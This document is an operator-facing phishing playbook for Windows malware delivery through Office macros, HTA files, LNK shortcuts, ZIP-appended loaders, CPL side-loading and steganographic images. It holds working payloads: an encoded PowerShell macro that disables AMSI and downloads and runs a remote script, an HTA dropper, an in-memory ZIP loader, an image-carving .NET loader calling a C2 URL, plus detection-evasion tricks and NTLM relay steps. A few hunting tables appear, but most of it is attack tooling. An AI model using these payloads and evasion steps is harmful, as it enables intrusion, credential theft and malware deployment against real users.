# Phishing Files & Documents — Operational Field Playbook

## Office Document Macro Delivery (Word/Excel/PowerPoint)

**When to use:** Delivering code execution to a Windows desktop via a document the victim opens.

**Preconditions:** Victim host has Microsoft Office installed and macro security permits execution (or the file bypasses validation). Office must not be patched against the technique in use.

### Extension disguise

1. Office validates file structure against the OfficeOpenXML standard before opening; a structurally broken file is never opened. Keep container structure valid — only change the extension.
2. Macro-enabled Office files use `.docm` (`.xlsm`, `.pptm`). Renaming preserves macro capability because Word dispatches on content, not extension.
3. RTF does not support macros by design, but a `.docm` renamed to `.rtf` is still handled by Word and still executes macros.

Verify which extensions local Office builds will execute:

```
assoc | findstr /i "word excel powerp"
```

4. A `.docx` referencing a remote template (File → Options → Add-ins → Manage: Templates → Go) that contains macros also executes macros.

### External image load (remote template fetch)

**When to use:** Trigger an outbound fetch / template-based macro execution without embedding VBA.

1. Insert → Quick Parts → Field.
2. Category: Links and References.
3. Field name: `includePicture`.
4. Filename or URL: `http://` / target URL.

### Autoload macro entry points

**When to use:** Getting the macro to fire on open rather than on manual run.

1. Use the most common entry points — they are widely documented but also widely detected:
   - `AutoOpen()`
   - `Document_Open()`
2. Confirm the target Office version has no policy disabling auto-macros; enterprise GPO/registry `VBAWarnings` will suppress all of the above.

Minimal auto-run stub:

```
Sub AutoOpen()
CreateObject("WScript.Shell").Exec ("powershell.exe -nop -Windowstyle hidden -ep bypass -enc JABhACAAPQAgACcAUwB5AHMAdABlAG0ALgBNAGEAbgBhAGcAZQBtAGUAbgB0AC4AQQB1AHQAbwBtAGEAdABpAG8AbgAuAEEAJwA7ACQAYgAgAD0AIAAnAG0AcwAnADsAJAB1ACAAPQAgACcAVQB0AGkAbABzACcACgAkAGEAcwBzAGUAbQBiAGwAeQAgAD0AIABbAFIAZQBmAF0ALgBBAHMAcwBlAG0AYgBsAHkALgBHAGUAdABUAHkAcABlACgAKAAnAHsAMAB9AHsAMQB9AGkAewAyAH0AJwAgAC0AZgAgACQAYQAsACQAYgAsACQAdQApACkAOwAKACQAZgBpAGUAbABkACAAPQAgACQAYQBzAHMAZQBtAGIAbAB5AC4ARwBlAHQARgBpAGUAbABkACgAKAAnAGEAewAwAH0AaQBJAG4AaQB0AEYAYQBpAGwAZQBkACcAIAAtAGYAIAAkAGIAKQAsACcATgBvAG4AUAB1AGIAbABpAGMALABTAHQAYQB0AGkAYwAnACkAOwAKACQAZgBpAGUAbABkAC4AUwBlAHQAVgBhAGwAdQBlACgAJABuAHUAbABsACwAJAB0AHIAdQBlACkAOwAKAEkARQBYACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADkAMgAuADEANgA4AC4AMQAwAC4AMQAxAC8AaQBwAHMALgBwAHMAMQAnACkACgA=")
End Sub
```

```
Sub AutoOpen()

Dim Shell As Object
Set Shell = CreateObject("wscript.shell")
Shell.Run "calc"

End Sub
```

Author-property exfiltration to a live PowerShell stdin:

```
Dim author As String
author = oWB.BuiltinDocumentProperties("Author")
With objWshell1.Exec("powershell.exe -nop -Windowsstyle hidden -Command-")
.StdIn.WriteLine author
.StdIn.WriteBlackLines 1
```

WMI process creation from macro:

```
Dim proc As Object
Set proc = GetObject("winmgmts:\\.\root\cimv2:Win32_Process")
proc.Create "powershell
```

### Metadata removal

**When to use:** Reducing attribution surface before delivery.

1. File → Info → Inspect Document → Inspect Document.
2. Click **Inspect**.
3. **Remove All** next to Document Properties and Personal Information.
4. Re-run Inspect and confirm no residual custom XML / hidden content remains.

### Legacy `.doc` export

**When to use:** Avoiding gateway blocking of `.docm` and avoiding the macro-enabled icon marker.

1. File → Save As → Save as type → **Word 97-2003 (.doc)**.
2. Verify the macro survived the down-conversion by reopening and checking the macro project.
3. Re-check extension association filtering on the target mail gateway — legacy `.doc` is also broadly filtered; confirm delivery actually lands.

### Macro generators

| Tool | Platform | Use |
|---|---|---|
| `macphish` | macOS | Generate AppleScript-based phishing payloads |
| Mythic Macro Generator | Windows | Build Office macro documents (injectors) |

## LibreOffice ODT Auto-Run Macro (Basic)

**When to use:** Target is LibreOffice rather than MS Office, or you need a non-Microsoft container.

**Preconditions:** LibreOffice Writer installed; macros allowed under Tools → Options → Security → Macro Security (set to at least "medium" or "all"; default high blocks unsigned macros).

1. Write the macro in Tools → Macros → Edit Basic.
2. Bind it to the document event: Tools → Customize → Events → **Open Document** → select the macro → OK.
3. Save as `.odt`.
4. For SMTP delivery, attach the file bytes, not the path string — the `@` prefix is mandatory with `swaks`:

```
swaks --server <smtp-host> --from <sender> --to <recipient> --attach @resume.odt
```

5. Note the doubled quotes inside the string: LibreOffice Basic uses `""` to escape a literal quote, so a payload ending in `==` balances as `==""")`.

```
Sub Shell
Shell("cmd /c powershell -enc BASE64_PAYLOAD"""")
End Sub
```

## HTA Files

**When to use:** Full-trust script execution without browser sandboxing; useful where Office macro policy blocks.

**Preconditions:** `mshta.exe` present — it ships with Internet Explorer, so a fully removed IE breaks this path. `wscript.shell` must be enabled by policy.

Minimal HTA:

```
<html>
<script language="VBScript">
Function Pwn()
Set shell = CreateObject("wscript.Shell")
shell.run "calc"
End Function
Pwn
</script>
</html>
```

Drop-and-execute HTA that writes and runs a binary then cleans up:

```
<html>
<script language="VBScript">
Function var_func()
var_shellcode = " "

Dim var_obj
Set var_obj = CreateObject("Scripting.FileSystemObject")
Dim var_stream
Dim var_tempdir
Dim var_tempexe
Dim var_basedir
Set var_tempdir = var_obj.GetSpecialFolder(2)
var_basedir = var_tempdir & "\" & var_obj.GetTempName()
var_obj.CreateFolder(var_basedir)
var_tempexe = var_basedir & "\" & "evil.exe"
Set var_stream = var_obj.CreateTextFile(var_tempexe, true , false)
For i = 1 to Len(var_shellcode) Step 2
var_stream.Write Chr(CLng("&H" & Mid(var_shellcode,i,2)))
Next
var_stream.Close
Dim var_shell
Set var_shell = CreateObject("Wscript.Shell")
var_shell.run var_tempexe, 0, true
var_obj.DeleteFile(var_tempexe)
var_obj.DeleteFolder(var_basedir)
End Function

var_func
self.close
</script>
</html>
```

## Fake Attachment Cards in HTML Email

**When to use:** Social engineering without a real attachment; per-recipient tracking of who opened.

**Preconditions:** Target mail client renders inline PNG MIME parts; recipient must have image loading enabled.

1. Build the card as four Base64-encoded inline PNG MIME parts inside a single anchor. The anchor href carries a per-recipient identifier as `?m=<target-id>` to track opens individually.
2. Write the href as protocol-relative: `//host/path?...` — browsers resolve it, but many URL extractors only match fully qualified `http(s)://` URLs and will miss it.
3. Defense-side verification steps (also useful for triage of inbound mail):
   - Inspect raw MIME, not the rendered attachment list.
   - Reconstruct how inline image parts compose into the card.
   - Identify the enclosing anchor.
   - Normalize protocol-relative hrefs before extracting URLs.

## Forcing NTLM Authentication (out-of-band)

**When to use:** Capture a victim's NetNTLM response to relay or crack.

**Preconditions:** Outbound HTTP(S) from the victim host to a listener you control; HTTP Basic/NTLM auth challenged on the listener.

1. Embed an invisible image reference in an email body or HTML page the victim opens — the request itself forces the NTLM handshake:

```
<img src="http://<listener>/<id>.png" width="0" height="0">
```

2. Alternative: send a link to a UNC path or a file-share path whose mere browsing triggers an authentication attempt (e.g. clicking a directory URL forces the client to authenticate to enumerate).
3. Capture the response and relay it — the credential material is not just a hash to crack; it can be relayed directly to an NTLM-enabled service (AD CS ESC8 / HTTP-NTLM relay).
4. Precondition for relay: the target service must not enforce channel binding / SMB signing, and must be reachable from your listener host.

## LNK → ftp.exe Local-Command Staging

**When to use:** Execute a local command file from a shortcut without an obvious PowerShell/cmd line, and without a network dependency.

**Preconditions:** Windows 8+ → the FTP command file must be UTF-8 encoded. No FTP server connection is required for the local-execution path.

1. Create the command file and name it with an image extension (e.g. `icon.ico`) so it looks like an asset.
2. A line beginning with `!` runs as a local command via `cmd /c` — it is not sent to any FTP server.
3. The full `!` line matters: `!more res.ico` only displays the file; piping it into `cmd` executes its contents:

```
!more res.ico|cmd
```

4. Point the shortcut target at:

```
ftp.exe -s:icon.ico
```

5. Chain to a second command file referenced from the first.
6. Persistence variant: a recurring task re-reads the writable command file rather than installing a new binary each update:

```
conhost --headless cmd /c more C:\Users\Public\Music\err.log|cmd
```

7. Constraint to verify during triage: `conhost` does not elevate beyond the task's configured user token, and the command file must exist and be readable at the moment the task fires.

## VHDX Shortcut with Hidden MSI and Decoy Document

**When to use:** Hide an installer inside a mounted volume next to a visible decoy.

**Preconditions:** VHDX mount requires the host to allow mounting (may be blocked by policy); MSI must install without elevation prompts for the custom action to fire as the interactive user.

1. Mount a VHDX that contains `Visa_Details.msi` and `Attachment-2.xls`.
2. Point the LNK at:

```
cmd.exe /c Visa_Details.msi & Attachment-2.xls
```

3. The `&` separator opens the decoy even if the installer command fails — the document opening is **not** evidence the MSI installed.
4. Analyze the MSI custom action: `Type 194` = EXE stored in the Binary table (`2`) + ignore-return-code (`64`) + asynchronous (`128`).
   - `64 + 128` → Windows Installer does not wait for the EXE to finish.
   - `128` alone → waits at the end of the sequence.
5. Triage: compare `CustomAction.Source` against the Binary table and check its position in `InstallExecuteSequence` before attributing execution to the embedded EXE.

## LNK Loaders + ZIP-Embedded Payloads (fileless chain)

**When to use:** Deliver as a ZIP with legitimate decoy documents; keep the real loader inside archive bytes so nothing executable lands on disk until memory execution.

**Preconditions:** Victim extracts the ZIP (Explorer auto-extracts archives but does **not** run the `.lnk` — the victim must click it). The host must allow PowerShell with `-ep bypass` semantics or the AMSI tamper below must succeed.

### Delivery

1. Build a ZIP containing two legitimate decoy documents (PDF/DOCX) and one `.lnk`.
2. Append the PowerShell loader to the **raw ZIP bytes after a unique marker** (example marker: `xFIQCV`).
3. The `.lnk` locates the ZIP, carves the payload after the marker, and runs it in memory.
4. Host the ZIP on a reputable PaaS subdomain (e.g. `*.herokuapp.com`); gate the payload by IP/UA so benign ZIPs are served to sandboxes.
5. Deliver the ZIP by email attachment; ZIP + `.lnk` often passes gateways that block `.docm`/`.exe`.

### Loader actions

1. Locate the original ZIP across common paths: Desktop, Downloads, Documents, `%TEMP%`, `%ProgramData%`, and the parent of the current working directory.
2. Find the hardcoded marker; everything after it is the embedded PowerShell payload.
3. Copy the ZIP to `%ProgramData%`, extract there, and open the decoy `.docx` to appear legitimate.
4. Disable AMSI for the current process.
5. Deobfuscate the next stage (e.g. strip `#` characters) and execute it in memory.

```
$marker = [Text.Encoding]::ASCII.GetBytes('xFIQCV')
$paths = @(
"$env:USERPROFILE\Desktop", "$env:USERPROFILE\Downloads", "$env:USERPROFILE\Documents",
"$env:TEMP", "$env:ProgramData", (Get-Location).Path, (Get-Item '..').FullName
)
$zip = Get-ChildItem -Path $paths -Filter *.zip -ErrorAction SilentlyContinue -Recurse | Sort-Object LastWriteTime -Descending | Select-Object -First 1
if(-not $zip){ return }
$bytes = [IO.File]::ReadAllBytes($zip.FullName)
$idx = [System.MemoryExtensions]::IndexOf($bytes, $marker)
if($idx -lt 0){ return }
$stage = $bytes[($idx + $marker.Length) .. ($bytes.Length-1)]
$code = [Text.Encoding]::UTF8.GetString($stage) -replace '#',''
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
Invoke-Expression $code
```

### Post-load behavior

1. The next stage typically decrypts Base64/XOR shellcode and executes it via `Reflection.Emit` + `VirtualAlloc` to avoid disk artifacts.
2. Persistence in the same chain: COM TypeLib hijacking of the Microsoft Web Browser control, so IE/Explorer or any app embedding it re-launches the payload.

### Hunting indicators

| Indicator | Detail |
|---|---|
| ZIP with ASCII marker appended | e.g. `xFIQCV` after archive data |
| `.lnk` enumerating parent/user folders | Locates ZIP, opens decoy document |
| AMSI tampering | `System.Management.Automation.AmsiUtils` → `amsiInitFailed` |
| Threading | Long business thread ending with a link on a trusted PaaS domain |

## LNK Decoy-First → Scheduled Task → Trusted CPL Side-Loading

**When to use:** Chain that needs a decoy to distract, a scheduled task for persistence, and a trusted Microsoft binary to load your CPL.

**Preconditions:** User-writable path (e.g. `C:\Users\Public\`); ability to create scheduled tasks; target host must have the trusted host binary (e.g. `Fondue.exe` / `APPWIZ.cpl` component) available.

### Staging

1. Create the shortcut masquerading as a PDF; target `conhost.exe` (or similar proxy) to spawn an obfuscated PowerShell downloader.
2. Split obvious tokens so naive string hunts for `iwr`, `gci`, `ren`, `cpi`, `schtasks` miss them:
   - `iw''r`, `g''c''i`, `r''e''n`, `c''p''i`, `&(g''cm sch*)`
3. Downloader fetches the decoy document first, opens it for the victim, then reconstructs the malicious files in the background.
4. Write payloads with junk extensions, then rename by stripping filler characters so `.exe` / `.cpl` only appear later.
5. Persistence — minute-based scheduled task running a trusted host binary from a user-writable path:

```
&(g''cm sch*) /create /Sc minute /tn GoogleErrorReport /tr "$env:PUBLIC\Fondue"
```

### Staging layout to recognize

| Path | Content |
|---|---|
| `C:\Users\Public\` | `.pdf` (decoy) |
| `C:\Users\Public\` | `.exe` (trusted host binary copy, e.g. `Fondue.exe`) |
| `C:\Users\Public\` | `.cpl` or `.dll` (attacker module) |
| `C:\Windows\Tasks\` | `.dat` (encrypted blob) |

### Why stage two is stealthy

1. The scheduled task repeatedly launches `Fondue.exe` from `C:\Users\Public\`.
2. `APPWIZ.cpl` is staged next to it and exports `RunFODW`, so the trusted Microsoft binary side-loads the attacker CPL instead of the legitimate system copy (DLL/CPL search order takes the same-directory file first).
3. The CPL then:
   - Reads an AES-256-CBC blob from `C:\Windows\Tasks\editor.dat`.
   - Decrypts via Windows CNG / `bcrypt.dll`.
   - Allocates executable memory and copies the decrypted shellcode.
   - Executes it indirectly by passing the shellcode pointer as the callback for `EnumUILanguagesW`.
4. Hunt that indirect-execution pattern specifically — malware often avoids a direct `((void(*)())buf)()` jump and abuses a legitimate callback-taking WinAPI to transfer execution.
5. The decrypted payload was Donut shellcode, which mapped the final PE fully in memory and patched AMSI/WLDP/ETW in the current process before handing off execution.

### Hunting pivots

| Pivot | Signal |
|---|---|
| `.lnk` → `powershell.exe` or `conhost.exe` | Immediately followed by a visible decoy document opening |
| Short-lived downloads to `C:\Users\Public\` | Immediate rename from nonsense extensions |
| Scheduled task with bland name | e.g. `GoogleErrorReport` executing from user-writable dir |
| Trusted binary loading `.cpl`/`.dll` | Loaded from the same non-system directory |
| Base64 blobs under `C:\Windows\Tasks\` | Read by the side-loaded module |

## Steganography-Delimited Payloads in Images

**When to use:** Hide a .NET DLL inside a benign-looking image to defeat file-content scanning and extension filters.

**Preconditions:** The loader must run before the DLL can be carved; the image must be fetched from a URL you control or a compromised host.

### Chain layout

| Stage | Action |
|---|---|
| 1 | Archived JS/VBS dropper → decodes embedded Base64 → launches PowerShell stager with `-nop -w hidden -ep bypass` |
| 2 | PowerShell stager → downloads image, carves marker-delimited Base64, loads .NET DLL in-memory, calls its method (e.g. `VAI`) with C2 URL and options |
| 3 | Loader retrieves final payload, typically injects via process hollowing into a trusted binary (commonly `MSBuild.exe`) |

### Marker format

Delimiters observed in the wild: `<<<sudo_png>>` … `<<sudo_odt>>>`. Everything between the start/end markers is Base64 of the .NET DLL.

### Carve and invoke

```
$url = "http://<host>/image.gif"
$out = Join-Path $env:TEMP "img.gif"
Invoke-WebRequest -Uri $url -OutFile $out
$txt = [Text.Encoding]::ASCII.GetString([IO.File]::ReadAllBytes($out))
$s = $txt.IndexOf("<<<sudo_png>>") + "<<<sudo_png>>".Length
$e = $txt.IndexOf("<<sudo_odt>>>")
$blob = $txt.Substring($s, $e - $s)
$bytes = [Convert]::FromBase64String(($blob -replace '\s',''))
$asm = [Reflection.Assembly]::Load($bytes)
$t = $asm.GetType("<Namespace>.<Type>")
$m = $t.GetMethod("VAI")
$m.Invoke($null, @("http://<c2>/gate", "<options>"))
```

### Detection

- Images containing long Base64 runs between uncommon marker tokens.
- JS/VBS loaders whose only purpose is `eval`/`Execute` of decoded Base64 that starts PowerShell with `-w hidden`.
- `.NET` assemblies with unusual static method names invoked via `Assembly.Load` on a byte array.
